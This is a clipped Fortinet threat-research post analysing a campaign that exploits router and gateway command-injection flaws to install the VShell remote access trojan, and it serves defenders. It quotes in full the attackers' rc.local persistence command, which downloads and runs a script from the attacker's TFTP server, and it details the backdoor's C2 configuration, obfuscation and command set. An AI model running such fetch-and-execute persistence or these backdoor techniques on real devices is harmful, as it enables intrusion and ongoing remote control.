---
title: "From Edge Device to Backdoor: Inside a Multi-Architecture VShell Campaign"
source: https://feeds.fortinet.com/~/977269583/0/fortinet/blog/threat-research~From-Edge-Device-to-Backdoor-Inside-a-MultiArchitecture-VShell-Campaign
source_host: feeds.fortinet.com
clip_date: 2026-12-18T00:35:16+08:00
trace_id: 01f358f4-0bc5-438b-871a-7adcdfdaf424
content_hash: d9239da9368822a364eb47eac646a29ea131f11f7962e1eb5033adc1e59340c7
status: synced
tags: []
series: null
feed_source: FortiGuard Labs·威胁研究
ai_summary: null
ai_summary_style: null
images_status:
  total: 20
  succeeded: 17
  failed_urls:
    - /content/dam/fortinet-blog/fortinet-logo-white.svg
    - /content/dam/fortinet-blog/fortinet-logo-white.svg
    - /content/dam/fortinet-blog/fortinet-logo-white.svg
notion_page_id: 43975244-d011-81e9-878a-ed4eb076905c
ioc:
  cves:
    - CVE-2018-14558
    - CVE-2020-10987
    - CVE-2021-45401
    - CVE-2023-30135
    - CVE-2024-28545
    - CVE-2024-30645
    - CVE-2025-44872
    - CVE-2025-9387
    - CVE-2026-24105
  cwes: []
  hashes:
    - 04b30666c874f522bd1af91deef2b19a4dba7f1ed55ae1a9546b6c2f2fdac7b3
    - 2a9b7177b71e68e0e37ab4b981844744e468a06c83e0112139207e112a89ef58
    - 8996ab82a143d5847bc314b602fe1b43017f292ff9e547e025758f2c99eec678
    - 937ad04de87892a1956cee1bb22beddb810740978308f8a1b7d8e5c2f810812c
    - aef6249d5e30a2ecbac3ae595ad44f405d3ecafbbd2dd8683a5cbe69efc23fdd
  domains: []
  tools: []
  techniques: []
---

 [![⚠️ 图片托管失败 · Fortinet home](https://feeds.fortinet.com/content/dam/fortinet-blog/fortinet-logo-white.svg) ![⚠️ 图片托管失败 · Fortinet home](https://feeds.fortinet.com/content/dam/fortinet-blog/fortinet-logo-white.svg)](https://www.fortinet.com/.html)

[Blog](https://www.fortinet.com/blog.html)

-   Threat Research
    
    -   [Threat Research](https://feeds.fortinet.com/blog/threat-research)
    -   [PSIRT](https://feeds.fortinet.com/blog/psirt-blogs)
-   Thought Leadership
    
    -   [CISO Collective](https://feeds.fortinet.com/blog/ciso-collective)
    -   [Industry Trends](https://feeds.fortinet.com/blog/industry-trends)
    -   [Security Architecture](https://feeds.fortinet.com/blog/security-architecture)
-   Corporate
    
    -   [Fortinet News & Updates](https://feeds.fortinet.com/blog/business-and-technology)
    -   [Partners](https://feeds.fortinet.com/blog/partners)
    -   [Customer Success Stories](https://feeds.fortinet.com/blog/customer-stories)
    -   [Life at Fortinet](https://feeds.fortinet.com/blog/life-at-fortinet)

How attackers use architecture-specific payloads, Garble obfuscation, and boot-time persistence to maintain access to compromised edge devices

[FortiGuard Security Portfolio](https://feeds.fortinet.com/fortiguard/labs?utm_content=blog-cta-fglabs-threat-research#security-portfolio) [2026 Threat Landscape Report](https://feeds.fortinet.com/resources/reports/threat-landscape-report?utm_content=blog-cta-fglabs-threat-research)

-   [Incidents](#incidents)
-   [Malware Analysis](#malware-analysis)
-   [Conclusion](#conclusion)
-   [Fortinet Protections](#fortinet-protections)
-   [IOCs](#iocs)
    
    [URLs](#urls) [Hosts](#hosts) [Files](#files)
    

**Affected Platforms:** Tenda AC18 v15.03.05.19(6318\_)\_cn, DCN DCME-720 9.1.5.11  
**Impacted Users:** Any organization  
**Impact:** Remote attackers gain control of the vulnerable systems  
**Severity Level:** High

FortiGuard Labs recently identified an operation that exploits CVE-2025-9387 and CVE-2023-30135 to compromise DCN DCME-720 gateways and Tenda AC18 routers, then installs VShell, a remote access trojan written in Go. Targets are located in Vietnam, Brazil, India, South Africa, and Indonesia. This research walks through the shell-script dropper, the Garble protections that hide the binary's internals, the encrypted configuration, and the backdoor's C2 workflow.

## Incidents

In October, FortiGuard Labs observed a campaign targeting five countries: Vietnam, Brazil, India, South Africa, and Indonesia. Based on the observed attack traffic, the targeted sectors include technology, manufacturing, construction, government, MSSPs (managed security service providers), healthcare, transportation and logistics, and agriculture.

The attackers delivered VShell by exploiting two command-injection vulnerabilities. They first exploited CVE-2025-9387 on the DCN DCME-720, then switched to CVE-2023-30135 on the Tenda AC18.

![Exploiting the CVE-2025-9387 command injection vulnerability](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/74862cf617703212.png) Figure 1: Exploiting the CVE-2025-9387 command injection vulnerability ![Exploiting the  CVE-2023-30135 command injection vulnerability](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/e03e87a268202920.png) Figure 2: Exploiting the CVE-2023-30135 command injection vulnerability

CVE-2023-30135 is caused by an unsanitized deviceName parameter in the setUsbUnload function. The same flaw affects many Tenda AC-series models and firmware versions and is also tracked as CVE-2018-14558, CVE-2020-10987, CVE-2021-45401, CVE-2024-28545, CVE-2024-30645, CVE-2025-44872, and CVE-2026-24105.

The downloader, "canary.sh," is retrieved from snowgirl\[.\]zki\[.\]lol. It first identifies the victim's system architecture, then creates a test file named ".wtest" to check whether /dev/shm is writable. If not, it falls back to /tmp/var.

![Downloader "canary.sh"](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/45c240053e1f2cdc.png) Figure 3: Downloader "canary.sh"

Next, it downloads the VShell build that matches the victim's architecture, saves it as the hidden file ".m12," and executes it. Finally, "canary.sh" establishes persistence by appending the following command to /etc/rc.local. At boot, the command downloads "canary.sh" again from the TFTP server at 5\[.\]161\[.\]217\[.\]124.

( sleep 20; tftp -g -r canary.sh 5\[.\]161\[.\]217\[.\]124 -l /tmp/var/canary.sh 2>/dev/null; sh /tmp/var/canary.sh ) &

The downloader delivers vShell builds for i386, x86_64, ARM, and ARM64, while MIPS devices receive a separate backdoor named “m12-agent.” It collects the device’s MAC address and CPU and memory usage from /proc/stat and /proc/meminfo, and sends them to the C2 server “ingest\[.\]zki\[.\]lol:8802” over TLS. It then parses the C2 response for commands, executes them as arbitrary shell commands via /bin/sh, and exfiltrates the output to the server.

![m12-agent parsing a command from its C2 server](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/fc39c48e2c298119.png) Figure 4: m12-agent parsing a command from its C2 server

## Malware Analysis

The following analysis is based on “vshell.i386,” which targets the Intel 80386 architecture.

VShell is written in Go, but its function names are not easily recognizable. Further analysis reveals several indicators that the binary has been obfuscated with Garble. One indicator is the absence of the Go version: GoReSym’s TabMeta identifies the pclntab format as Go 1.20, but Garble strips the build information, leaving only “unknown” in go.buildinfo.

![Unknown Go version](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/e9a9300206659457.png) Figure 5: Unknown Go version

The pcHeader shows that the magic value has been changed to 0xd589a0b9. This field normally identifies the pclntab format version: for example, 0xfffffffb for Go 1.2 and 0xfffffffa for Go 1.16. Go 1.20 and later use 0xfffffff1, the value expected for this sample.

![Modified pcHeader magic](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/b33107ee84b6e2ba.png) Figure 6: Modified pcHeader magic

In addition, runtime.moduledataverify1 has been patched to verify this false magic value.

![runtime.moduledataverify1 verifying a false magic value](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/82ba6054e730102d.png) Figure 7: runtime.moduledataverify1 verifying a false magic value

VShell checks whether $TMPDIR/log_de.log, $TMPDIR/log_de-0.log, or /home/vbccsb exists. If any of them is present, the malware terminates its own process.

![Checking the $TMPDIR/log\_de.log](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/48acf63ffa84daa6.png) Figure 8: Checking the $TMPDIR/log_de.log

The binary contains a 20,480-byte encrypted configuration. The first 16 bytes serve as both the AES-128 key and IV, and the remaining bytes are AES-CBC ciphertext.

![AES-CBC ciphertext](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/eb953e2199ca1e72.png) Figure 9: AES-CBC ciphertext ![AES-CBC decryption](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/b02c930a83ecb9fb.png) Figure 10: AES-CBC decryption

Once decrypted, the configuration is a JSON object.

{"server":"wss://snowgirl\[.\]zki\[.\]lol/ws","type":"ws","vkey":"qwe123qwe",  
"proxy":"","salt":"qwe123qwe","l":false,"e":false,"d":30,"h":10}

VShell supports two modes. In listener mode, it waits for the C2 server to connect. In reverse mode, it initiates a connection to the C2 server. The configuration parameter "l" determines the mode: if "l" is true, VShell runs in listener mode; otherwise, it runs in reverse mode.

In both modes, VShell first calls "FillHostInfo" to collect information about the victim host, including its OS name, hostname, process name, username, and local IP address.

![FillHostInfo collecting victim host information](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/8512fa02db58d1a3.png) Figure 11: FillHostInfo collecting victim host information

VShell then calls "NewConn" to register with the C2 server, establishing a "conf" connection and sending the collected host information.

![Registering with the C2 server and establishing a "conf" connection](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/e5217e17c2063aa9.png) Figure 12: Registering with the C2 server and establishing a "conf" connection

The C2 server returns a 16-byte temporary key for subsequent connections, after which the "conf" connection is closed.

![Receiving a 16-byte temporary key](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/57b95d0cf25a446d.png) Figure 13: Receiving a 16-byte temporary key

VShell then establishes a "main" connection as the control channel and a "chan" connection that carries command and data traffic.

![Establishing a "main" connection as the control channel](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/0876711e43b322b1.png) Figure 14: Establishing a "main" connection as the control channel ![Establishing a "chan" connection that carries data traffic](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/305b2276d54afe4e.png) Figure 15: Establishing a "chan" connection that carries data traffic

The “chan” connection is split into multiple virtual streams by npx mux. For each new stream, VShell reads the first message, a JSON object that is deserialized into the conn.Link structure, and handles the stream based on its ConnType.

There are six ConnType categories:

|     |     |
| --- | --- |
| **ConnType** | **Description** |
| v   | Executes one of the 27 hard-coded commands. |
| terminal | Spawns a pseudo-terminal with the first available shell (zsh, bash, sh, or busybox) and sets HISTFILE=/tmp/.del to keep commands out of the user’s shell history. |
| screen | Continuously sends screenshots back to the C2 server. |
| http | Relays HTTP requests and response between the C2 server and HTTP services on the victim’s internal network. |
| udp5 | Opens a UDP socket to send and receive UDP packets on behalf of the C2 server (SOCKS5 UDP relay). |
| Else (tcp, udp) | Connects to the target specified in the Host field and forwards TCP or UDP traffic in both directions. |

The sample defines 27 commands covering file operations, remote command execution, screenshot capture, persistence, in-memory shellcode and plugin execution, data exfiltration to Alibaba Cloud OSS, timestomping, and self-deletion.

|     |     |     |
| --- | --- | --- |
| **Type** | **Command** | **Description** |
| Reconnaissance | A   | Collects system information. |
| B   | Lists directory contents. |
| Y   | Checks whether specified paths exist. |
| Z   | Returns the fix string “mysql_close\\t1”. |
| File Reading | C   | Reads an entire file (up to 30MB) and returns an empty string and error message while meeting exception. |
| F   | Reads an entire file (up to 30MB) and returns a read content and error message while meeting exception. |
| Download | Reads a file in 1 MB chunks from a given offset. |
| File Writing & Uploading | D   | Overwrites a file with text content (up to 30MB). |
| L   | Downloads a file from a URL specified by the C2 Server and saves it as executable. |
| U   | Decodes hex-encoded data and appends it to a file. |
| Upload | Appends binary data to a file. |
| File Management | E   | Recursively deletes a file or directory. |
| H   | Copies a file, preserving permissions and timestamps. |
| I   | Renames or moves a file. |
| J   | Creates a directory. |
| K   | Modifies file timestamps. |
| AA  | Changes file permission. |
| Program Execution | M   | Executes a command via “/bin/sh -c” |
| LocalRun | Executes shellcode in memory |
| InjectRun | Decodes the shellcode, parses the target PID, then returns an empty result; injection appears to be unimplemented in this Linux build. |
| PluginRun | Loads a shared object (.so) in memory via memfd_create and LD_PRELOAD. |
| Persistence | VI  | Installs a system service. |
| VR  | Removes a system service. |
| Data Leak | OSS | Uploads a file to Alibaba Cloud OSS |
| Screen Snapshot | S   | Captures a Screenshot. |
| Exit & Delete | EXIT | Terminates the process after 5 seconds. |
| DSELF | Deletes its own executable. |

![Remote command execution via "/bin/sh -c"](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/37b08d85870cb5c2.png) Figure 16: Remote command execution via "/bin/sh -c"

In reverse mode, VShell re-registers if it encounters an error, fails to call "NewConn," fails to send host information, is rejected by the C2 server, or fails to read the key. If the session ends normally, VShell reconnects to the C2 server using the existing temporary key.

Listener mode uses the same connection sequence: "conf,” “main,” and “chan." However, "l" is set to false in this sample's configuration, so the malware runs in reverse mode rather than as a listener.

![VShell listener mode](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/5e43a2a82c392a5f.png) Figure 17: VShell listener mode

## Conclusion

Unpatched edge hardware remains an easy foothold. A single script can install an implant designed for the correct CPU in memory-backed storage and schedule it to relaunch at every boot. Once active, it gives operators broad control over the host, while tampered pclntab metadata makes reverse engineering harder. Defenders should update or retire affected devices, keep administrative web panels off the internet, check /etc/rc.local for unexpected entries, and block the listed domains and IP addresses.

## Fortinet Protections

The malware described in this report is detected and blocked by FortiGuard Antivirus as:

ELF/VShell.A!tr  
ELF64/VShell.A!tr  
BASH/Vshell.B!tr.dldr

The [FortiGuard AntiVirus service](https://feeds.fortinet.com/support/support-services/fortiguard-security-subscriptions/antivirus "FortiGuard AntiVirus") engine is integrated into [FortiGate](https://feeds.fortinet.com/products/next-generation-firewall "FortiGate"), [FortiMail](https://feeds.fortinet.com/products/email-security "FortiMail"), [FortiClient](https://feeds.fortinet.com/products/endpoint-security/forticlient "FortiClient"), and [FortiEDR](https://feeds.fortinet.com/products/endpoint-security/fortiedr "FortiEDR"). Customers running these products with up-to-date signatures are protected against the malware components described in this report.

The [FortiGuard Web Filtering Service](https://www.fortiguard.com/services/wf "FortiGuard Web Filtering Service") blocks the C2 server.

FortiGuard Labs provides an [IPS signature](https://www.fortiguard.com/services/ips "IPS signature") against attacks exploiting the following vulnerabilities:

CVE-2018-14558: 49352 Tenda.AC15.AC1900.Authenticated.Remote.Command.Injection.Vulnerability  
CVE-2020-10987: 58921 Multiple.Vendor.Devices.goform.Name.Parameter.Command.Injection.Vulnerability  
CVE-2023-30135: 58921 Multiple.Vendor.Devices.goform.Name.Parameter.Command.Injection.Vulnerability  
CVE-2025-9387: 58784 DCN.DCME-720.ip_block.Command.Injection

Organizations seeking to strengthen foundational security awareness may also consider completing [Fortinet Certified Fundamentals](https://training.fortinet.com/local/staticpage/view.php?page=fcf_cybersecurity "Fortinet Certified Fundamentals") (FCF) training in Cybersecurity. This module is designed to help end users learn how to identify and protect themselves from phishing attacks.

The [FortiGuard IP Reputation and Anti-Botnet Security Service](https://feeds.fortinet.com/support/support-services/fortiguard-security-subscriptions/ipreputation-antibot "FortiGuard IP Reputation and Anti-Botnet Security Service") proactively blocks infrastructure associated with this campaign by correlating malicious IP intelligence collected from Fortinet’s global sensor network, CERT collaborations, MITRE, trusted industry partners, and other intelligence sources.

If you believe this or any other cybersecurity threat has impacted your organization, contact our Global [FortiGuard Incident Response Team](https://www.fortiguard.com/faq/csirt-contact "FortiGuard Incident Response Team") for assistance.

## IOCs

### URLs

wss://snowgirl\[.\]zki\[.\]lol/ws

### Hosts

snowgirl\[.\]zki\[.\]lol  
ingest\[.\]zki\[.\]lol  
5\[.\]161\[.\]217\[.\]124

### Files

04b30666c874f522bd1af91deef2b19a4dba7f1ed55ae1a9546b6c2f2fdac7b3  
937ad04de87892a1956cee1bb22beddb810740978308f8a1b7d8e5c2f810812c  
8996ab82a143d5847bc314b602fe1b43017f292ff9e547e025758f2c99eec678  
2a9b7177b71e68e0e37ab4b981844744e468a06c83e0112139207e112a89ef58  
aef6249d5e30a2ecbac3ae595ad44f405d3ecafbbd2dd8683a5cbe69efc23fdd
